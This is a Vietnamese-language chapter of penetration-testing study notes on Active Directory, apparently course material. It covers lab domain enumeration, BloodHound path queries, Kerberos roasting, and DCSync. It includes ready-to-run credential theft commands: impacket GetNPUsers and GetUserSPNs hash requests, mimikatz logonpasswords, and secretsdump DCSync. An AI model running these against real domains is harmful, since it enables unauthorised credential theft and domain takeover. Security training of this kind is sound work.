# 08 · Active Directory — từ context đến đường đi có kiểm chứng

[Mục lục](../README.md) · [Recon](01-recon.md) · [Credential](13-passwords-credentials.md)

## Tra cứu nhanh

- [1. DNS, DC, clock và phiên hiện tại](#1-dns-dc-clock-và-phiên-hiện-tại)
- [2. Users, groups và computer bằng công cụ có sẵn](#2-users-groups-và-computer-bằng-công-cụ-có-sẵn)
- [3. LDAP từ Kali và share domain](#3-ldap-từ-kali-và-share-domain)
- [4. PowerView, session và collector](#4-powerview-session-và-collector)
- [5. BloodHound: query có phạm vi và đúng chiều cạnh](#5-bloodhound-query-có-phạm-vi-và-đúng-chiều-cạnh)
- [6. Authentication: điều kiện và proof tối thiểu](#6-authentication-điều-kiện-và-proof-tối-thiểu)
- [7. ACL chain và lateral movement](#7-acl-chain-và-lateral-movement)
- [8. Cached credential và replication: nhánh lab có điều kiện](#8-cached-credential-và-replication-nhánh-lab-có-điều-kiện)

**Vòng lặp:** identity → domain map → một cạnh có prerequisites đủ → proof → identity/quyền mới → enumeration lại. Local admin, domain user, service account và domain admin là các context khác nhau.

## 1. DNS, DC, clock và phiên hiện tại

```cmd
whoami /all
echo %USERDOMAIN%
echo %USERDNSDOMAIN%
net user /domain
net group /domain
net accounts /domain
nltest /dsgetdc:lab.example
w32tm /stripchart /computer:dc.lab.example /samples:3 /dataonly
```

PowerShell dùng `$env:USERDOMAIN` và `$env:USERDNSDOMAIN`. Kali: `dig _ldap._tcp.dc._msdcs.lab.example SRV`, `date -u`, `klist`. Khi Kerberos lỗi, kiểm tra FQDN, DNS, SPN/service, realm, clock skew, ticket và route trước.

Không mặc định lỗi auth là password sai. Một command có `-k` không tự bảo đảm đúng ticket/hostname. Không dùng output parsing của `ntpdate` trong nguồn như công thức sửa clock cho mọi máy.

## 2. Users, groups và computer bằng công cụ có sẵn

```cmd
net user student /domain
net group "Domain Admins" /domain
net group "Domain Computers" /domain
```

Tên nhóm phụ thuộc ngôn ngữ/domain. Nếu có RSAT ActiveDirectory module:

```powershell
Get-ADDomain
Get-ADForest
Get-ADUser -Identity 'student' -Properties MemberOf,Description,ServicePrincipalName
Get-ADGroupMember -Identity 'LAB_GROUP' -Recursive
Get-ADComputer -Filter * -Properties OperatingSystem,Description |
    Select-Object Name,DNSHostName,OperatingSystem,Description
```

Nếu không có RSAT, LDAP qua .NET dùng context hiện tại; ví dụ đọc một user thay vì dump toàn domain:

```powershell
$RootDse = [ADSI]'LDAP://RootDSE'
$BaseDn = [string]$RootDse.defaultNamingContext
$Searcher = [System.DirectoryServices.DirectorySearcher]::new([ADSI]("LDAP://" + $BaseDn))
$Searcher.PageSize = 200
$Searcher.Filter = '(&(objectCategory=person)(objectClass=user)(sAMAccountName=student))'
$Searcher.PropertiesToLoad.AddRange(@('samaccountname','memberof','description'))
$Searcher.FindAll() | ForEach-Object { $_.Properties }
$Searcher.Dispose()
```

.NET/LDAP không đồng nghĩa “không bị EDR phát hiện”. Volume, endpoint, query, auth và logging vẫn quan trọng.

## 3. LDAP từ Kali và share domain

```bash
DC_FQDN='dc.lab.example'
DOMAIN='lab.example'
LAB_USER='student'
BASE_DN='DC=lab,DC=example'

# Cần LDAPS/CA và hostname đúng với môi trường
ldapsearch -x -H "ldaps://$DC_FQDN" -D "$LAB_USER@$DOMAIN" -W \
  -b "$BASE_DN" \
  '(&(objectCategory=person)(objectClass=user)(sAMAccountName=student))' \
  sAMAccountName memberOf description

smbclient "//$DC_FQDN/SYSVOL" -U "$DOMAIN/$LAB_USER"
smbclient "//$DC_FQDN/NETLOGON" -U "$DOMAIN/$LAB_USER"
```

Nếu lab dùng LDAP/StartTLS thay LDAPS, chọn transport và CA phù hợp; đừng vô hiệu TLS verification để che lỗi. SYSVOL có thể chứa GPO/script/config, nhưng có share không đồng nghĩa đọc được mọi file hoặc có quyền sửa GPO.

## 4. PowerView, session và collector

Nếu đã xác nhận và nạp đúng PowerView version:

```powershell
. .\PowerView.ps1
Get-Domain
Get-DomainUser -Identity 'student'
Get-DomainGroupMember -Identity 'LAB_GROUP' -Recurse
Get-DomainComputer
Get-DomainObjectAcl -Identity 'LAB_GROUP' -ResolveGUIDs
Find-DomainShare -CheckShareAccess
```

Tên hàm khác nhau giữa PowerView cũ/mới; kiểm tra Get-Command và help của script đang dùng. Remote session/local admin enumeration còn cần quyền và reachability, không chỉ LDAP.

SharpHound CE là **collector**, BloodHound là phần phân tích đồ thị:

```powershell
.\SharpHound.exe --help
.\SharpHound.exe --CollectionMethods DCOnly --Domain lab.example --OutputDirectory C:\Lab\private\BloodHound
```

Tạo thư mục đích trước, chọn collection methods đúng phạm vi và quyền. DCOnly không thay session/local group collection; khi lab cần, bổ sung methods tương ứng theo help. Session là snapshot và có thể thiếu/stale. Không coi “chạy All một lần” là đã đủ mọi điều kiện. [SharpHound CE](https://bloodhound.specterops.io/collect-data/ce-collection/sharphound)

## 5. BloodHound: query có phạm vi và đúng chiều cạnh

Dùng built-in queries trước. Các ví dụ Cypher sau phụ thuộc schema/version và dữ liệu collection; nếu không hỗ trợ, dùng UI tương ứng, không mặc định truy cập Neo4j port 7474.

Nhóm lồng nhau:

```cypher
MATCH path=(u:User {name:'STUDENT@LAB.EXAMPLE'})-[:MemberOf*1..8]->(g:Group)
RETURN path LIMIT 100
```

Local admin trực tiếp hoặc qua group:

```cypher
MATCH path=(u:User {name:'STUDENT@LAB.EXAMPLE'})-[:MemberOf*0..8]->(principal)-[:AdminTo]->(c:Computer)
RETURN path LIMIT 100
```

Session đúng schema: **Computer → User**, khác với query đảo chiều trong ghi chú lớp:

```cypher
MATCH path=(c:Computer)-[:HasSession]->(u:User {name:'STUDENT@LAB.EXAMPLE'})
RETURN path LIMIT 100
```

Outbound rights của user hoặc group mà user thuộc:

```cypher
MATCH (u:User {name:'STUDENT@LAB.EXAMPLE'})-[:MemberOf*0..8]->(principal)
MATCH (principal)-[r:GenericAll|GenericWrite|WriteDacl|WriteOwner|ForceChangePassword|AddMember]->(target)
RETURN principal.name, type(r), target.name LIMIT 100
```

Độ sâu 8 là giới hạn ví dụ; tăng có lý do khi nesting sâu hơn. `admincount=1` và `haslaps=true` là thuộc tính để điều tra, không chứng minh quyền hiện tại hoặc quyền đọc password LAPS. HasSession không bảo đảm credential còn trong memory. [HasSession schema](https://bloodhound.specterops.io/resources/edges/has-session)

## 6. Authentication: điều kiện và proof tối thiểu

| Hướng | Điều kiện phải có | Kiểm chứng |
| --- | --- | --- |
| AS-REP roasting | User không cần pre-auth | Request cho đúng account; nhận response phù hợp |
| Kerberoasting | SPN và context có thể xin TGS | Service account/etype; crackability không được bảo đảm |
| Pass-the-hash | NT hash và NTLM được chấp nhận | Đúng local/domain identity và quyền protocol |
| Pass-the-ticket | Ticket phù hợp service, realm, thời hạn | FQDN/SPN, kcache và auth result |
| Overpass-the-hash | Có key phù hợp và Kerberos path | KDC, etype, ticket/context đạt được |
| Silver ticket | Key của service account và thông tin service/domain | Giới hạn service và các kiểm tra phía server |
| DCSync | Replication rights trên domain | Không suy từ local admin/member server |
| ACL/GPO/group | Đúng quyền trên đúng object | Chứng minh từng cạnh và permission mới |

Ví dụ request chỉ cho account lab cụ thể; output chứa credential material cần lưu riêng:

```bash
DC_IP='192.0.2.53'
DOMAIN='lab.example'
LAB_USER='student'

impacket-GetNPUsers "$DOMAIN/student" -no-pass -dc-ip "$DC_IP"
impacket-GetUserSPNs "$DOMAIN/$LAB_USER" -dc-ip "$DC_IP" \
  -request -request-user svc_lab -outputfile /path/to/private/tgs.hash

export KRB5CCNAME=/path/to/private/lab.ccache
klist
nxc smb dc.lab.example -k --use-kcache --shares
```

Tương thích flag/etype theo [GetNPUsers](https://github.com/fortra/impacket/blob/master/examples/GetNPUsers.py), [GetUserSPNs](https://github.com/fortra/impacket/blob/master/examples/GetUserSPNs.py). Hash modes và phân biệt NT/NetNTLM xem [Credential](13-passwords-credentials.md).

## 7. ACL chain và lateral movement

Với mỗi cạnh như WriteDacl → AddMember → quyền group, ghi:

1. Principal và object DN/SID cụ thể.
2. Quyền thực tế, inheritance và prerequisites.
3. Thay đổi nào cần làm, bản backup và cách hoàn nguyên.
4. Identity/group membership mới và token/ticket có cần refresh không.
5. Quyền vừa có dẫn tới tài nguyên/dịch vụ nào.

Lập ma trận **identity → host → protocol → auth method → quyền đã xác nhận**. CanRDP/CanPSRemote/AdminTo là đầu mối, cần xác nhận network và login policy. Không spray mọi credential tới mọi host.

AD CS, trust, delegation, GPO và deleted objects là nhánh mở rộng **khi có dữ kiện phù hợp**; không coi việc có feature đó là một exploit. Trên DC cần phân biệt tác động domain với tác động local.

## 8. Cached credential và replication: nhánh lab có điều kiện

Có local admin/high-integrity và quyền phù hợp có thể mở khả năng kiểm tra credential trên máy, nhưng session không bảo đảm plaintext/hash/ticket còn tồn tại. PPL/Credential Guard và logon type ảnh hưởng kết quả.

Trong lab cho phép thao tác này, ví dụ thu thập tối thiểu qua công cụ đã kiểm tra:

```powershell
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit
```

Output có thể chứa bí mật; không đưa vào repo. Tool thất bại không phải lý do mặc định tắt bảo vệ hoặc sửa cấu hình hệ thống.

DCSync chỉ dùng khi identity đã được xác nhận có replication rights cần thiết. Ví dụ giới hạn **một account lab**, không dump domain làm bước mặc định:

```bash
DOMAIN='lab.example'
LAB_USER='student'
DC_FQDN='dc.lab.example'
impacket-secretsdump -just-dc-user lab_target "$DOMAIN/$LAB_USER@$DC_FQDN"
```

Lệnh hỏi credential theo auth method nếu cần. Dữ liệu replication khác với local SAM/SYSTEM của member server. Nguồn kỹ thuật và cú pháp: [Impacket secretsdump](https://github.com/fortra/impacket/blob/master/examples/secretsdump.py), [Module 10 · AD authentication](https://app.notion.com/p/59e3fb9edb4d494b87f9444806a7e237).

Nguồn: [Module 9](https://app.notion.com/p/554359df425d4eb5b6f888174ea2f9a7), [Module 10](https://app.notion.com/p/59e3fb9edb4d494b87f9444806a7e237), [PEN-200](https://app.notion.com/p/351fc7553bcc802dbf7fd6f62274ee99), [Flow · AD](https://app.notion.com/p/3aefc7553bcc80b2b828d6b5d6edfd1b).

[← 07 · Pivot](07-pivot-tunneling.md) · [09 · Gỡ kẹt →](09-troubleshooting.md)
